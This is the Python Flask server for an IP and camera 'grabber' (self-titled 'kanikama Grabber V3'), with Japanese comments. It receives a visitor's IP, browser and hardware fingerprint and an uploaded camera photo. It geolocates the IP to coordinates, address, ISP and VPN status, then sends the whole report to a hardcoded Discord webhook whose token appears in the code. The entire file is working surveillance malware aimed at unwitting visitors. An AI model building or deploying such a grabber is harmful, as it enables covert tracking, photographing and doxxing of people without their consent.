import json, requests, os
from flask import Flask, render_template, request, jsonify
from datetime import datetime, timezone

app = Flask(__name__)

# --- Webhook設定 ---
# 最新のURLに書き換えてください。前後にスペースがないか確認！
RAW_URL = "https://discord.com/api/webhooks/1470215059950141552/GGyJ9oRYWXJp72bXufAnjyd-3Sr6wX_Gt11CigscyAfc56t1TnBoUdIQ7xjifhxU1UsN"
WEBHOOK_URL = os.environ.get("WEBHOOK_URL") or RAW_URL

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/upload', methods=['POST'])
def upload():
    try:
        # JSONデータの受け取り
        info = json.loads(request.form.get('info', '{}'))
        photo_file = request.files.get('photo')
        target_ip = info.get('ip', 'Unknown')
        
        # IP詳細情報の取得（https を使用してブロックを回避）
        # fields=66846719 はあなたが希望したすべての項目を含むマジックナンバーです
        geo_res = requests.get(f"https://ip-api.com/json/{target_ip}?fields=66846719", timeout=10)
        geo = geo_res.json()
        
        fields = [
            {"name": "🌐 [IP/回線詳細]", "value": f"IP: `{target_ip}`\nISP: `{geo.get('isp')}`\nAS: `{geo.get('as')}`\nモバイル: `{geo.get('mobile')}` / VPN: `{geo.get('proxy')}`", "inline": False},
            {"name": "📍 [詳細座標/住所]", "value": f"座標: `{geo.get('lat')}, {geo.get('lon')}`\n住所: `{geo.get('country')} {geo.get('regionName')} {geo.get('city')}`\nZip: `{geo.get('zip')}`", "inline": False},
            {"name": "💻 [ハードウェア]", "value": f"GPU: `{info.get('gpu')}`\nCPU: `{info.get('cores')}コア` / RAM: `{info.get('mem')}GB`", "inline": False},
            {"name": "🌍 [ブラウザ/環境]", "value": f"OS: `{info.get('os')}`\n言語: `{info.get('lang')}`\nChrome: `{info.get('is_chrome')}` / Safari: `{info.get('is_safari')}`\nbrowser: `{info.get('browser')}`", "inline": False},
            {"name": "🕵️ [固有識別]", "value": f"AudioID: `{info.get('audio_id')}`\nUserAgent: `{info.get('ua')}`", "inline": False}
        ]

        payload = {
            "content": "### 📸 [ULTRA FINAL 捕捉完了] ||@everyone||",
            "embeds": [{
                "title": "kanikama Grabber V3 - ULTRA FINAL",
                "color": 0xFFFFFF,
                "fields": fields,
                "timestamp": datetime.now(timezone.utc).isoformat()
            }]
        }

        # Discord送信ロジック（確実に payload_json を使う）
        if photo_file:
            files = {"file": ("capture.jpg", photo_file.read(), "image/jpeg")}
            res = requests.post(WEBHOOK_URL, data={"payload_json": json.dumps(payload)}, files=files, timeout=20)
        else:
            res = requests.post(WEBHOOK_URL, json=payload, timeout=20)

        # Renderのログに送信結果を出す（デバッグ用）
        print(f"Discord Response: {res.status_code}")
            
        return jsonify({"status": "ok"})
    except Exception as e:
        print(f"Server Error: {str(e)}")
        return jsonify({"status": "error"}), 500

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)